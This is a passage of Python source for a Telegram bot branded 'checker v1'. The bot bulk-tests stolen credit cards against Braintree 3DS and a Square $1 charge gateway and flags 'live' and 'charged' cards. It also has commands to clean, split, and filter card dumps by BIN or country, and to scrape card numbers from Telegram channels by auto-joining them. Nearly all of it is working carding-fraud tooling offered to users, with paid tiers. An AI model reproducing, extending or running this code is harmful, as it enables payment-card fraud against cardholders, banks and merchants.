               'authenticate_attempt_successful': ('Passed (Attempt)', '✅'),
               'challenge_required': ('OTP', '🔐'),
               'authenticate_frictionless_failed': ('Failed', '⚠️'),
               'authenticate_rejected': ('Not Enrolled', '⚠️'),
               'lookup_card_error': ('Not Enrolled', '⚠️')}
    if message in mapping: ds, se = mapping[message]
    elif status == 'ERROR': ds, se = 'Error', '❌'
    else: ds, se = message or 'Unknown', '❓'
    return premium_emoji(f"""💳 #brantree_3ds [{mode}]
- - - - - - - - - - - - - - - - - - - - - -
📋 𝗖𝗖 : <code>{card_full}</code>
📌 𝗥𝗲𝘀𝗽𝗼𝗻𝘀𝗲 : <code>{message}</code>
{se} 𝗦𝘁𝗮𝘁𝘂𝘀 : {ds}
⏱ 𝗧𝗶𝗺𝗲 : <code>{taken}s</code>
- - - - - - - - - - - - - - - - - - - - - -
📊 𝗜𝗻𝗳𝗼 : <code>{info}</code>
🏦 𝗕𝗮𝗻𝗸 : <code>{bank}</code>
🌐 𝗖𝗼𝘂𝗻𝘁𝗿𝘆 : <code>{country}</code>
👤 𝗥𝗲𝗾 𝗕𝘆 : @{username} ({user_status})
- - - - - - - - - - - - - - - - - - - - - -
🤖 checker v1""")

async def format_square_response(card_full, result, taken, username, user_status, mode="Single"):
    bin_number = card_full.split("|")[0][:6]
    info, bank, country = await get_bin_info(bin_number)
    status = result.get("status", "ERROR")
    message = result.get("message", "")
    if status == "CHARGE": se, st = "🔥", "Charge $1"
    elif status == "LIVE": se, st = "💵", "Live (Insufficient)"
    elif status == "DECLINED": se, st = "❌", "Declined"
    else: se, st = "⚠️", "Error"
    return premium_emoji(f"""💳 #Square_1$ [{mode}]
- - - - - - - - - - - - - - - - - - - - - -
📋 𝗖𝗖 : <code>{card_full}</code>
📌 𝗥𝗲𝘀𝗽𝗼𝗻𝘀𝗲 : <code>{message}</code>
{se} 𝗦𝘁𝗮𝘁𝘂𝘀 : {st}
⏱ 𝗧𝗶𝗺𝗲 : <code>{taken}s</code>
- - - - - - - - - - - - - - - - - - - - - -
📊 𝗜𝗻𝗳𝗼 : <code>{info}</code>
🏦 𝗕𝗮𝗻𝗸 : <code>{bank}</code>
🌐 𝗖𝗼𝘂𝗻𝘁𝗿𝘆 : <code>{country}</code>
👤 𝗥𝗲𝗾 𝗕𝘆 : @{username} ({user_status})
- - - - - - - - - - - - - - - - - - - - - -
🤖 checker v1""")
# ==================== File Processors ====================
async def process_braintree_file(file_path, chat_id, gateway_name="Braintree 3DS", username="Unknown"):
    user_id = chat_id
    stop_users[user_id] = False
    try:
        pc = oc = dc = nc = fc = ec = 0
        counter = 0
        approved_cards = []
        panel_msg = await bot.send_message(chat_id, premium_emoji("💳 Braintree 3DS Checking..."))
        loop = asyncio.get_event_loop()
        with open(file_path, 'r', encoding='utf-8', errors='ignore') as f:
            lines = f.readlines()
        valid_cards = []
        for line in lines:
            valid_cards.extend(extract_cards_from_text(line))
        total = len(valid_cards)
        if total == 0:
            await bot.send_message(chat_id, premium_emoji("❌ No valid cards found."))
            return
        us = get_user_status(user_id)
        for card_full in valid_cards:
            if stop_users.get(user_id):
                await bot.send_message(chat_id, premium_emoji("🛑 Stopped."))
                break
            counter += 1
            t0 = time.time()
            rd = await loop.run_in_executor(None, bt_checker.check_card, card_full)
            taken = round(time.time() - t0, 2)
            status = rd.get('status', 'ERROR')
            msg = rd.get('message', '')
            enr = rd.get('enrolled', 'N/A')
            if status == 'PASSED':
                pc += 1
                approved_cards.append(f"{card_full} | PASSED | {msg} | Enrolled: {enr}")
                await bot.send_message(chat_id, await format_braintree_response(card_full, rd, taken, username, us, "Mass"))
            elif status == 'OTP_REQUIRED':
                oc += 1
                approved_cards.append(f"{card_full} | OTP_REQUIRED | {msg} | Enrolled: {enr}")
                await bot.send_message(chat_id, await format_braintree_response(card_full, rd, taken, username, us, "Mass"))
            elif status == 'DECLINED': dc += 1
            elif status == 'NOT_ENROLLED': nc += 1
            elif status == 'FAILED': fc += 1
            else: ec += 1
            markup = kb([[{"text": "🛑 STOP", "callback_data": f"stop_mass_{user_id}"}]])
            emoji = STATUS_EMOJI.get(status, '❓')
            panel = f"""⚡ {gateway_name}
⏱ 𝐓𝐢𝐦𝐞: <code>{taken}s</code>
{emoji} 𝐑𝐞𝐬𝐮𝐥𝐭: <code>{status}: {msg[:60]}</code>
- - - - - - - - - - - - - - - -
✅ 𝐀𝐩𝐩𝐫𝐨𝐯𝐞𝐝: <code>{pc + oc}</code>
🚫 𝐃𝐞𝐜𝐥𝐢𝐧𝐞𝐝: <code>{dc}</code>
⚠️ 𝐍𝐨𝐭 𝐄𝐧𝐫𝐨𝐥𝐥𝐞𝐝: <code>{nc}</code>
- - - - - - - - - - - - - - - -
💳 𝐂𝐚𝐫𝐝: <code>{card_full}</code>
- - - - - - - - - - - - - - - -
📊 𝐓𝐨𝐭𝐚𝐥: <code>{counter}/{total}</code>"""
            try:
                await bot.edit_message_text(premium_emoji(panel), chat_id, panel_msg.message_id, reply_markup=markup)
            except Exception: pass
            await asyncio.sleep(1)
        await bot.send_message(chat_id, premium_emoji(f"🚀 {gateway_name} complete!\n📊 Total: {counter}\n✅ Approved: {pc + oc} (PASSED: {pc} | OTP: {oc})\n🚫 Declined: {dc}\n⚠️ Not Enrolled: {nc}"))
        if approved_cards:
            af = f"approved_{user_id}_{int(time.time())}.txt"
            with open(af, 'w', encoding='utf-8') as f:
                f.write("\n".join(approved_cards))
            with open(af, 'rb') as f:
                await bot.send_document(chat_id, f, caption=premium_emoji(f"✅ 𝐀𝐏𝐏𝐑𝐎𝐕𝐄𝐃 𝐂𝐚𝐫𝐝𝐬\n📊 Total: <code>{len(approved_cards)}</code>\n🔐 OTP: {oc} | ✅ PASSED: {pc}"))
            os.remove(af)
        try: os.remove(file_path)
        except Exception: pass
    except Exception as e:
        await bot.send_message(chat_id, premium_emoji(f"❌ Error: {e}"))

async def process_square_file(file_path, chat_id, gateway_name="Square 1$", username="Unknown"):
    global hit_counter
    if not HAS_PLAYWRIGHT:
        await bot.send_message(chat_id, premium_emoji("❌ Playwright not installed on the server."))
        return
    user_id = chat_id
    stop_users[user_id] = False
    try:
        charge = live = declined = errors = 0
        counter = 0
        with open(file_path, 'r', encoding='utf-8', errors='ignore') as f:
            lines = f.readlines()
        valid_cards = []
        for line in lines:
            valid_cards.extend(extract_cards_from_text(line))
        total = len(valid_cards)
        if total == 0:
            await bot.send_message(chat_id, premium_emoji("❌ No valid cards found."))
            return
        panel_msg = await bot.send_message(chat_id, premium_emoji("🧪 Square 1$ Checking..."))
        us = get_user_status(user_id)
        for card_full in valid_cards:
            if stop_users.get(user_id):
                await bot.send_message(chat_id, premium_emoji("🛑 Stopped."))
                return
            counter += 1
            t0 = time.time()
            result = await check_square_card(card_full)
            taken = round(time.time() - t0, 2)
            status = result.get("status", "ERROR")
            msg = result.get("message", "")
            if status == "CHARGE":
                charge += 1
                text = await format_square_response(card_full, result, taken, username, us, "Mass")
                m = await bot.send_message(chat_id, text)
                try: await bot.pin_chat_message(chat_id, m.message_id, disable_notification=True)
                except Exception: pass
                hit_counter += 1
                await send_hit(chat_id, hit_counter, username, "🔥 Charge $1", msg, gateway_name)
            elif status == "LIVE":
                live += 1
                text = await format_square_response(card_full, result, taken, username, us, "Mass")
                await bot.send_message(chat_id, text)
                hit_counter += 1
                await send_hit(chat_id, hit_counter, username, "💵 Live (Insufficient)", msg, gateway_name)
            elif status == "DECLINED":
                declined += 1
            else:
                errors += 1
            markup = kb([[{"text": "🛑 STOP", "callback_data": f"stop_mass_{user_id}"}]])
            panel = f"""⚡ {gateway_name}
⏱ 𝐓𝐢𝐦𝐞: <code>{taken}s</code>
⚡ 𝐑𝐞𝐬𝐮𝐥𝐭: <code>{msg[:80]}</code>
- - - - - - - - - - - - - - - -
🔥 𝐂𝐡𝐚𝐫𝐠𝐞: <code>{charge}</code>
💵 𝐋𝐢𝐯𝐞: <code>{live}</code>
❌ 𝐃𝐞𝐜𝐥𝐢𝐧𝐞𝐝: <code>{declined}</code>
⚠️ 𝐄𝐫𝐫𝐨𝐫: <code>{errors}</code>
- - - - - - - - - - - - - - - -
💳 𝐂𝐚𝐫𝐝: <code>{card_full}</code>
- - - - - - - - - - - - - - - -
📊 𝐓𝐨𝐭𝐚𝐥: <code>{counter}/{total}</code>"""
            try:
                await bot.edit_message_text(premium_emoji(panel), chat_id, panel_msg.message_id, reply_markup=markup)
            except Exception: pass
            await asyncio.sleep(1)
        await bot.send_message(chat_id, premium_emoji(f"🚀 {gateway_name} complete!\n📊 Total: {counter} | 🔥 {charge} | 💵 {live} | ❌ {declined} | ⚠️ {errors}"))
    except Exception as e:
        await bot.send_message(chat_id, premium_emoji(f"❌ Error: {e}"))

# ==================== Tools: clean, split, bin, fl ====================
async def _download_doc(message):
    os.makedirs("downloads", exist_ok=True)
    fi = await bot.get_file(message.document.file_id)
    df = await bot.download_file(fi.file_path)
    fp = f"downloads/{message.document.file_id}.txt"
    with open(fp, 'wb') as f:
        f.write(df)
    return fp

@bot.message_handler(commands=['clean'])
async def clean_command(message):
    if banned_guard(message): return
    if not message.reply_to_message or not message.reply_to_message.document:
        await bot.reply_to(message, premium_emoji("💡 Reply to a file with /clean")); return
    msg = await bot.reply_to(message, premium_emoji("🧹 Cleaning..."))
    try:
        fp = await _download_doc(message.reply_to_message)
        with open(fp, 'r', encoding='utf-8', errors='ignore') as f:
            lines = f.readlines()
        total = len(lines)
        valid = []
        seen = set()
        removed = 0
        for line in lines:
            found = extract_cards_from_text(line)
            if not found: removed += 1; continue
            for c in found:
                if is_expired(c): removed += 1; continue
                if c in seen: removed += 1; continue
                seen.add(c); valid.append(c)
        out = f"downloads/clean_{message.from_user.id}_{int(time.time())}.txt"
        with open(out, 'w', encoding='utf-8') as f:
            for c in valid: f.write(c + "\n")
        pct = (len(valid) / total * 100) if total else 0
        text = f"""🧹 𝐂𝐥𝐞𝐚𝐧 𝐂𝐨𝐦𝐩𝐥𝐞𝐭𝐞!
- - - - - - - - - - - - - - - -
📊 𝐓𝐨𝐭𝐚𝐥: <code>{total}</code>
✅ 𝐊𝐞𝐩𝐭: <code>{len(valid)}</code>
❌ 𝐑𝐞𝐦𝐨𝐯𝐞𝐝: <code>{removed}</code>
📈 𝐏𝐫𝐢𝐯𝐚𝐭𝐞 %: <code>{pct:.1f}%</code>
- - - - - - - - - - - - - - - -
🤖 checker v1"""
        await bot.edit_message_text(premium_emoji(text), message.chat.id, msg.message_id)
        if valid:
            with open(out, 'rb') as f:
                await bot.send_document(message.chat.id, f, caption=premium_emoji(f"✅ Cleaned ({len(valid)})"))
        try: os.remove(fp); os.remove(out)
        except Exception: pass
    except Exception as e:
        await bot.edit_message_text(premium_emoji(f"❌ Error: {e}"), message.chat.id, msg.message_id)

@bot.message_handler(commands=['split'])
async def split_command(message):
    if banned_guard(message): return
    if not message.reply_to_message or not message.reply_to_message.document:
        await bot.reply_to(message, premium_emoji("💡 Reply to a file with /split [number]")); return
    args = message.text.split()[1:]
    if not args:
        await bot.reply_to(message, premium_emoji("💡 Usage: <code>/split [parts]</code>")); return
    try:
        np = int(args[0])
        if np < 2:
            await bot.reply_to(message, premium_emoji("❌ Minimum parts is 2")); return
    except Exception:
        await bot.reply_to(message, premium_emoji("❌ Invalid number")); return
    msg = await bot.reply_to(message, premium_emoji("📁 Splitting..."))
    try:
        fp = await _download_doc(message.reply_to_message)
        with open(fp, 'r', encoding='utf-8', errors='ignore') as f:
            lines = f.readlines()
        cards = []
        for line in lines:
            cards.extend(extract_cards_from_text(line))
        total = len(cards)
        if total == 0:
            await bot.edit_message_text(premium_emoji("❌ No valid cards."), message.chat.id, msg.message_id)
            try: os.remove(fp)
            except Exception: pass
            return
        per = total // np
        if per < SPLIT_MIN_PER_PART:
            mx = max(2, total // SPLIT_MIN_PER_PART)
            await bot.edit_message_text(premium_emoji(f"❌ Cannot split into {np} parts.\n\n📊 Total: <code>{total}</code>\n📉 Min/part: <code>{SPLIT_MIN_PER_PART}</code>\n✅ Max parts: <code>{mx}</code>"), message.chat.id, msg.message_id)
            try: os.remove(fp)
            except Exception: pass
            return
        username = message.from_user.username or message.from_user.first_name or "Unknown"
        text = f"""📁 𝐏𝐚𝐫𝐭𝐬 𝐂𝐨𝐦𝐩𝐥𝐞𝐭𝐞!
- - - - - - - - - - - - - - - -
⚡ 𝐏𝐚𝐫𝐭𝐬: <code>{np}</code>
⚡ 𝐏𝐞𝐫 𝐏𝐚𝐫𝐭: <code>{per}</code>
⚡ 𝐓𝐨𝐭𝐚𝐥: <code>{total}</code>
- - - - - - - - - - - - - - - -
⚡ 𝐁𝐲: @{username}
- - - - - - - - - - - - - - - -
🤖 checker v1"""
        await bot.edit_message_text(premium_emoji(text), message.chat.id, msg.message_id)
        for i in range(np):
            s = i * per
            e = s + per if i < np - 1 else total
            part = cards[s:e]
            pf = f"downloads/part_{i+1}_{message.from_user.id}_{int(time.time())}.txt"
            with open(pf, 'w', encoding='utf-8') as f:
                for c in part: f.write(c + "\n")
            with open(pf, 'rb') as f:
                await bot.send_document(message.chat.id, f, caption=premium_emoji(f"📁 Part {i+1}/{np} - {len(part)} cards"))
            os.remove(pf)
        os.remove(fp)
    except Exception as e:
        await bot.edit_message_text(premium_emoji(f"❌ Error: {e}"), message.chat.id, msg.message_id)

@bot.message_handler(commands=['bin'])
async def bin_search(message):
    if banned_guard(message): return
    args = message.text.split()[1:]
    if not args:
        await bot.reply_to(message, premium_emoji("💡 Usage: <code>/bin 531260</code>")); return
    prefix = args[0].strip()
    if len(prefix) < 6 or not prefix.isdigit():
        await bot.reply_to(message, premium_emoji("❌ Prefix must be at least 6 digits")); return
    msg = await bot.reply_to(message, premium_emoji(f"🔍 Searching <code>{prefix}</code>..."))
    try:
        found = []
        for sd in ["downloads", "."]:
            if not os.path.exists(sd): continue
            for fn in os.listdir(sd):
                if not fn.endswith('.txt'): continue
                try:
                    with open(os.path.join(sd, fn), 'r', encoding='utf-8', errors='ignore') as f:
                        for line in f:
                            for c in extract_cards_from_text(line):
                                if c.startswith(prefix): found.append(c)
                except Exception: continue
        found = list(set(found))
        if not found:
            await bot.edit_message_text(premium_emoji(f"❌ No cards starting with <code>{prefix}</code>"), message.chat.id, msg.message_id)
            return
        rf = f"downloads/bin_{prefix}_{message.from_user.id}_{int(time.time())}.txt"
        with open(rf, 'w', encoding='utf-8') as f:
            for c in found: f.write(c + "\n")
        text = f"""🔍 𝐁𝐈𝐍 𝐒𝐞𝐚𝐫𝐜𝐡
- - - - - - - - - - - - - - - -
🔢 𝐏𝐫𝐞𝐟𝐢𝐱: <code>{prefix}</code>
📊 𝐅𝐨𝐮𝐧𝐝: <code>{len(found)}</code>
- - - - - - - - - - - - - - - -
🤖 checker v1"""
        await bot.edit_message_text(premium_emoji(text), message.chat.id, msg.message_id)
        with open(rf, 'rb') as f:
            await bot.send_document(message.chat.id, f, caption=premium_emoji(f"📁 {len(found)} cards"))
        os.remove(rf)
    except Exception as e:
        await bot.edit_message_text(premium_emoji(f"❌ Error: {e}"), message.chat.id, msg.message_id)

# ==================== /fl ====================
FL_STORAGE = {}

def _cards_from_file(fp):
    if not os.path.exists(fp): return []
    seen = set()
    with open(fp, 'r', encoding='utf-8', errors='ignore') as f:
        for line in f:
            for c in extract_cards_from_text(line):
                if c in seen: continue
                seen.add(c)
    return list(seen)

async def _resolve_countries(cards):
    out = {}
    bin_cache = {}
    for c in cards:
        b = c[:6]
        if b not in bin_cache:
            try: bin_cache[b] = await get_country_code(b)
            except Exception: bin_cache[b] = "Unknown"
        country = bin_cache[b] or "Unknown"
        out.setdefault(country, []).append(c)
    return out

@bot.message_handler(commands=['fl'])
async def fl_command(message):
    if banned_guard(message): return
    args = message.text.split()[1:]
    if args:
        target = args[0].strip().upper()
        if not message.reply_to_message or not message.reply_to_message.document:
            await bot.reply_to(message, premium_emoji("💡 Reply to a file with <code>/fl US</code>")); return
        msg = await bot.reply_to(message, premium_emoji(f"🌐 Filtering for <code>{target}</code>..."))
        try:
            fp = await _download_doc(message.reply_to_message)
            cards = _cards_from_file(fp)
            out = await _resolve_countries(cards)
            tc = []
            for cn, cs in out.items():
                if cn.upper() == target or target in cn.upper(): tc.extend(cs)
            if not tc:
                await bot.edit_message_text(premium_emoji(f"❌ No cards for <code>{target}</code>"), message.chat.id, msg.message_id)
                try: os.remove(fp)
                except Exception: pass
                return
            rf = f"downloads/fl_{target}_{message.from_user.id}_{int(time.time())}.txt"
            with open(rf, 'w', encoding='utf-8') as f:
                for c in tc: f.write(c + "\n")
            await bot.edit_message_text(premium_emoji(f"✅ Found <code>{len(tc)}</code> cards for <code>{target}</code>"), message.chat.id, msg.message_id)
            with open(rf, 'rb') as f:
                await bot.send_document(message.chat.id, f, caption=premium_emoji(f"🌐 {target} — {len(tc)} cards"))
            try: os.remove(fp); os.remove(rf)
            except Exception: pass
        except Exception as e:
            await bot.edit_message_text(premium_emoji(f"❌ Error: {e}"), message.chat.id, msg.message_id)
        return
    if not message.reply_to_message or not message.reply_to_message.document:
        await bot.reply_to(message, premium_emoji("💡 Reply to a file with <code>/fl</code> or <code>/fl US</code>")); return
    msg = await bot.reply_to(message, premium_emoji("🌐 Analyzing countries..."))
    try:
        fp = await _download_doc(message.reply_to_message)
        cards = _cards_from_file(fp)
        if not cards:
            await bot.edit_message_text(premium_emoji("❌ No valid cards."), message.chat.id, msg.message_id)
            try: os.remove(fp)
            except Exception: pass
            return
        out = await _resolve_countries(cards)
        sk = f"{message.from_user.id}_{int(time.time())}"
        FL_STORAGE[sk] = {"fp": fp, "country_map": out, "chat_id": message.chat.id}
        sc = sorted(out.items(), key=lambda kv: len(kv[1]), reverse=True)
        lines = ["🌐 <b>Countries found:</b>", ""]
        rows = []
        for cn, cs in sc: lines.append(f"• <b>{cn}</b> — <code>{len(cs)}</code>")
        lines.append("")
        lines.append("👇 Tap a country to filter:")
        buttons = []
        for cn, cs in sc[:40]:
            if not cn or cn.lower() == "unknown": continue
            buttons.append({"text": f"{cn} ({len(cs)})", "callback_data": f"fl_pick_{sk}_{cn}"[:64]})
        for i in range(0, len(buttons), 2): rows.append(buttons[i:i+2])
        await bot.edit_message_text(premium_emoji("\n".join(lines)), message.chat.id, msg.message_id, reply_markup=kb(rows))
    except Exception as e:
        await bot.edit_message_text(premium_emoji(f"❌ Error: {e}"), message.chat.id, msg.message_id)

@bot.callback_query_handler(func=lambda call: call.data.startswith("fl_pick_"))
async def fl_pick_callback(call):
    try: await bot.answer_callback_query(call.id)
    except Exception: pass
    try:
        parts = call.data.split("_", 3)
        sk = parts[2]
        cn = parts[3] if len(parts) > 3 else ""
        entry = FL_STORAGE.get(sk)
        if not entry:
            try: await bot.answer_callback_query(call.id, "Expired. Run /fl again.", show_alert=True)
            except Exception: pass
            return
        ccards = None
        for c, cs in entry["country_map"].items():
            if c.upper() == cn.upper(): ccards = cs; break
        if not ccards:
            try: await bot.answer_callback_query(call.id, "No cards for this country.", show_alert=True)
            except Exception: pass
            return
        rf = f"downloads/fl_{cn}_{int(time.time())}.txt"
        with open(rf, 'w', encoding='utf-8') as f:
            for c in ccards: f.write(c + "\n")
        with open(rf, 'rb') as f:
            await bot.send_document(entry["chat_id"], f, caption=premium_emoji(f"🌐 <b>{cn}</b> — <code>{len(ccards)}</code> cards"))
        try: os.remove(rf)
        except Exception: pass
    except Exception as e:
        try: await bot.answer_callback_query(call.id, f"Error: {e}", show_alert=True)
        except Exception: pass

# ==================== /scr ====================
async def _resolve_channel(link):
    link = link.strip()
    if "t.me/+" in link or "joinchat" in link:
        m = re.search(r'(?:t\.me/\+|joinchat/)([A-Za-z0-9_-]+)', link)
        if not m: return None, "Invalid invite link", None, False, False
        ih = m.group(1)
        try:
            info = await tg_client(CheckChatInviteRequest(ih))
            if isinstance(info, tl_types.ChatInviteAlready): return info.chat, None, ih, False, False
            if isinstance(info, tl_types.ChatInvitePeek): return info.chat, None, ih, False, False
            if isinstance(info, tl_types.ChatInvite): return None, None, ih, True, False
        except FloodWaitError as e: return None, f"FloodWait: {e.seconds}s", ih, False, False
        except Exception as e: return None, f"Invite check failed: {e}", ih, False, False
        return None, None, ih, True, False
    m = re.match(r'https?://t\.me/([A-Za-z0-9_]{4,})', link) or re.match(r'@?([A-Za-z0-9_]{4,})', link)
    if not m: return None, "Invalid link", None, False, False
    un = m.group(1)
    try:
        e = await tg_client.get_entity(un)
        return e, None, None, False, False
    except ChannelPrivateError: return None, "private", None, False, False
    except UsernameNotOccupiedError: return None, "not_found", None, False, False
    except UsernameInvalidError: return None, "invalid_username", None, False, False
    except Exception as e:
        s = str(e).lower()
        if "stars" in s or "premium" in s: return None, "stars_required", None, False, True
        return None, f"resolve_error: {e}", None, False, False

async def _join_channel(link, ih):
    if ih:
        try:
            await tg_client(ImportChatInviteRequest(ih))
            return True, None, False
        except InviteRequestSentError: return False, "join_request_sent", False
        except FloodWaitError as e: return False, f"floodwait_{e.seconds}", False
        except Exception as e:
            s = str(e).lower()
            if "stars" in s or "payment" in s: return False, "stars_required", True
            return False, f"join_failed: {e}", False
    try:
        e = await tg_client.get_entity(link)
        await tg_client(JoinChannelRequest(e))
        return True, None, False
    except InviteRequestSentError: return False, "join_request_sent", False
    except Exception as e:
        s = str(e).lower()
        if "stars" in s or "payment" in s: return False, "stars_required", True
        return False, f"join_failed: {e}", False

async def scrape_channel(link, amount, user_id):
    if not tg_client:
        return {"error": "Telethon not configured. Use /set_session first."}
    limit = get_scr_limit(user_id)
    if amount > limit:
        return {"error": f"Limit exceeded. Your max is {limit} per call."}
    t_start = time.time()
    entity, err, ih, needs_join, is_stars = await _resolve_channel(link)
    if err == "private": return {"error": "Channel is private and you're not a member."}
    if err == "not_found": return {"error": "Channel/Group not found."}
    if err == "invalid_username": return {"error": "Invalid username."}
    if err == "stars_required" or is_stars: return {"error": "stars_required", "stars": True, "link": link}
    if err and not needs_join: return {"error": err}
    if needs_join:
        joined, jerr, sflag = await _join_channel(link, ih)
        if sflag: return {"error": "stars_required", "stars": True, "link": link}
        if jerr == "join_request_sent": return {"error": "join_request_sent"}
        if jerr and jerr.startswith("floodwait"): return {"error": jerr}
        if not joined and jerr: return {"error": jerr}
        entity, err, _, _, _ = await _resolve_channel(link)
        if not entity: return {"error": f"Joined but cannot resolve: {err}"}
    if not entity: return {"error": "Cannot resolve entity."}
    cards = set()
    removed = 0
    scanned = 0
    async for msg in tg_client.iter_messages(entity, limit=None):
        scanned += 1
        if not msg or not msg.message: continue
        for c in extract_cards_from_text(msg.message):
            if len(cards) >= amount: break
            if is_expired(c): removed += 1; continue
            cards.add(c)
        if len(cards) >= amount: break
        if scanned > amount * 50 + 5000: break
    return {"cards": list(cards), "found": len(cards), "removed": removed,
            "scanned": scanned, "time": round(time.time() - t_start, 2), "amount": amount}

@bot.message_handler(commands=['scr'])
async def scr_command(message):
    if banned_guard(message): return
    args = message.text.split()[1:]
    if len(args) < 2:
        await bot.reply_to(message, premium_emoji("💡 Usage: <code>/scr [link] [amount]</code>")); return
    link = args[0].strip()
    try:
        amount = int(args[1])
        if amount <= 0: raise ValueError
    except Exception:
        await bot.reply_to(message, premium_emoji("❌ Invalid amount.")); return
    user_id = message.from_user.id
    limit = get_scr_limit(user_id)
    if amount > limit:
        await bot.reply_to(message, premium_emoji(f"❌ Max {limit} for your tier.")); return
    if not tg_client:
        await bot.reply_to(message, premium_emoji("❌ Telethon not configured. Ask admin to use /set_session.")); return
    msg = await bot.reply_to(message, premium_emoji(f"📥 Scraping <code>{link}</code> for {amount} cards..."))
    try:
        res = await scrape_channel(link, amount, user_id)
        if res.get("error") == "stars_required":
            await bot.edit_message_text(premium_emoji(f"⭐ <b>Channel requires Telegram Stars.</b>\n\n🔗 {link}\n\nPay for the channel, then re-run /scr."), message.chat.id, msg.message_id)
            return
        if res.get("error") == "join_request_sent":
            await bot.edit_message_text(premium_emoji(f"⏳ <b>Join request sent.</b>\n\nWait for admin approval on <code>{link}</code>."), message.chat.id, msg.message_id)
            return
        if res.get("error"):
            await bot.edit_message_text(premium_emoji(f"❌ {res['error']}"), message.chat.id, msg.message_id); return
        cards = res["cards"]; found = res["found"]; removed = res["removed"]
        taken = res["time"]; amt = res["amount"]
        un = message.from_user.username or message.from_user.first_name or "Unknown"
        if found == 0:
            await bot.edit_message_text(premium_emoji("❌ No cards extracted."), message.chat.id, msg.message_id); return
        rf = f"downloads/scr_{user_id}_{int(time.time())}.txt"
        with open(rf, 'w', encoding='utf-8') as f:
            for c in cards: f.write(c + "\n")
        cond = f"\n• 𝐂𝐨𝐧𝐝𝐢𝐭𝐢𝐨𝐧: channel only had <code>{found}</code>" if found < amt else ""
        text = f"""📥 𝐒𝐜𝐫𝐚𝐩𝐞 𝐑𝐞𝐬𝐮𝐥𝐭
- - - - - - - - - - - - - - - -
🔗 𝐋𝐢𝐧𝐤: <code>{link}</code>
🎯 𝐀𝐦𝐨𝐮𝐧𝐭: <code>{amt}</code>
✅ 𝐅𝐨𝐮𝐧𝐝: <code>{found}</code>
🗑 𝐑𝐞𝐦𝐨𝐯𝐞𝐝: <code>{removed}</code>{cond}
⏱ 𝐓𝐢𝐦𝐞: <code>{taken}s</code>
👤 𝐑𝐞𝐪 𝐁𝐲: @{un}
- - - - - - - - - - - - - - - -
🤖 checker v1"""
        await bot.edit_message_text(premium_emoji(text), message.chat.id, msg.message_id)
        with open(rf, 'rb') as f:
            await bot.send_document(message.chat.id, f, caption=premium_emoji(f"📥 {found} cards extracted"))
        try: os.remove(rf)
        except Exception: pass
    except Exception as e:
        await bot.edit_message_text(premium_emoji(f"❌ Error: {e}"), message.chat.id, msg.message_id)

# ==================== /vbv & /sq ====================
@bot.message_handler(commands=['vbv'])
async def vbv_check(message):
    if banned_guard(message): return
    uid = message.from_user.id
    ALL_USERS.add(uid)
    if uid not in ADMINS and (uid not in VIP_USERS or VIP_USERS[uid] < time.time()):
        now = time.time()
        if now - last_check_time.get(uid, 0) < ANTI_SPAM_SECONDS:
            await bot.reply_to(message, premium_emoji(f"⏳ Wait {ANTI_SPAM_SECONDS}s.")); return
        last_check_time[uid] = now
    args = message.text.split()[1:]
    if not args:
        await bot.reply_to(message, premium_emoji("💡 Usage: <code>/vbv [card]</code>")); return
    card = " ".join(args)
    msg = await bot.reply_to(message, premium_emoji("💳 Checking Braintree 3DS..."))
    t0 = time.time()
    loop = asyncio.get_event_loop()
    rd = await loop.run_in_executor(None, bt_checker.check_card, card)
    taken = round(time.time() - t0, 2)
    un = message.from_user.username or message.from_user.first_name or "Unknown"
    us = get_user_status(uid)
    text = await format_braintree_response(card, rd, taken, un, us, "Single")
    try: await bot.edit_message_text(text, message.chat.id, msg.message_id)
    except Exception: pass

@bot.message_handler(commands=['sq'])
async def sq_check(message):
    if banned_guard(message): return
    global hit_counter
    uid = message.from_user.id
    ALL_USERS.add(uid)
    if uid not in ADMINS and (uid not in VIP_USERS or VIP_USERS[uid] < time.time()):
        now = time.time()
        if now - last_check_time.get(uid, 0) < ANTI_SPAM_SECONDS:
            await bot.reply_to(message, premium_emoji(f"⏳ Wait {ANTI_SPAM_SECONDS}s.")); return
        last_check_time[uid] = now
    if not HAS_PLAYWRIGHT:
        await bot.reply_to(message, premium_emoji("❌ Playwright not installed on the server.")); return
    args = message.text.split()[1:]
    if not args:
        await bot.reply_to(message, premium_emoji("💡 Usage: <code>/sq [card]</code>")); return
    card = " ".join(args)
    msg = await bot.reply_to(message, premium_emoji("🧪 Checking Square 1$...\n⏱ up to 3 minutes"))
    t0 = time.time()
    result = await check_square_card(card)
    taken = round(time.time() - t0, 2)
    un = message.from_user.username or message.from_user.first_name or "Unknown"
    us = get_user_status(uid)
    text = await format_square_response(card, result, taken, un, us, "Single")
    try: await bot.edit_message_text(text, message.chat.id, msg.message_id)
    except Exception: pass
    if result.get("status") == "CHARGE":
        hit_counter += 1
        await send_hit(message.chat.id, hit_counter, un, "🔥 Charge $1", result.get("message", ""), "Square 1$")
    elif result.get("status") == "LIVE":
        hit_counter += 1
        await send_hit(message.chat.id, hit_counter, un, "💵 Live (Insufficient)", result.get("message", ""), "Square 1$")

@bot.message_handler(commands=['stop'])
async def stop(message):
    if banned_guard(message): return
    stop_users[message.from_user.id] = True
    await bot.reply_to(message, premium_emoji("🛑 Stopping..."))

# ==================== Menus ====================
def _main_menu_rows():
    return [
        [{"text": "Gateways Auth", "callback_data": "auth_panel", "style": "success", "icon_custom_emoji_id": PREMIUM_EMOJI_IDS["BOT"]},
         {"text": "Gateways Charge", "callback_data": "check_panel", "style": "primary", "icon_custom_emoji_id": PREMIUM_EMOJI_IDS["GATE"]}],
        [{"text": "Plans", "callback_data": "vip_cmds", "style": "primary", "icon_custom_emoji_id": PREMIUM_EMOJI_IDS["VIP"]},
         {"text": "Tools", "callback_data": "tools_panel", "style": "primary", "icon_custom_emoji_id": PREMIUM_EMOJI_IDS["TOOLS"]}],
        [{"text": "My Account", "callback_data": "my_account", "style": "danger", "icon_custom_emoji_id": PREMIUM_EMOJI_IDS["ADMIN"]}],
    ]

@bot.message_handler(commands=['start'])
async def start(message):
    if banned_guard(message): return
    ALL_USERS.add(message.from_user.id)
    un = message.from_user.username or "No Username"
    text = premium_emoji(f"⚡ Welcome! @{un} ⚡\n- - - - - - - - - - - - - - - - - - - - - -\n🚀 Bot Status: Online")
    try:
        await bot.send_photo(
            message.chat.id,
            photo="AgACAgQAAxkBAAFZH5lrHJYHOTFj0f9ecsEFs9O0Z-MvEgAC0BJrG83dKVNfdSsIMlJYHQEAAwIAA3kAAz0E",
            caption=text,
            reply_markup=kb(_main_menu_rows())
        )
    except Exception:
        await bot.send_message(message.chat.id, text, reply_markup=kb(_main_menu_rows()))

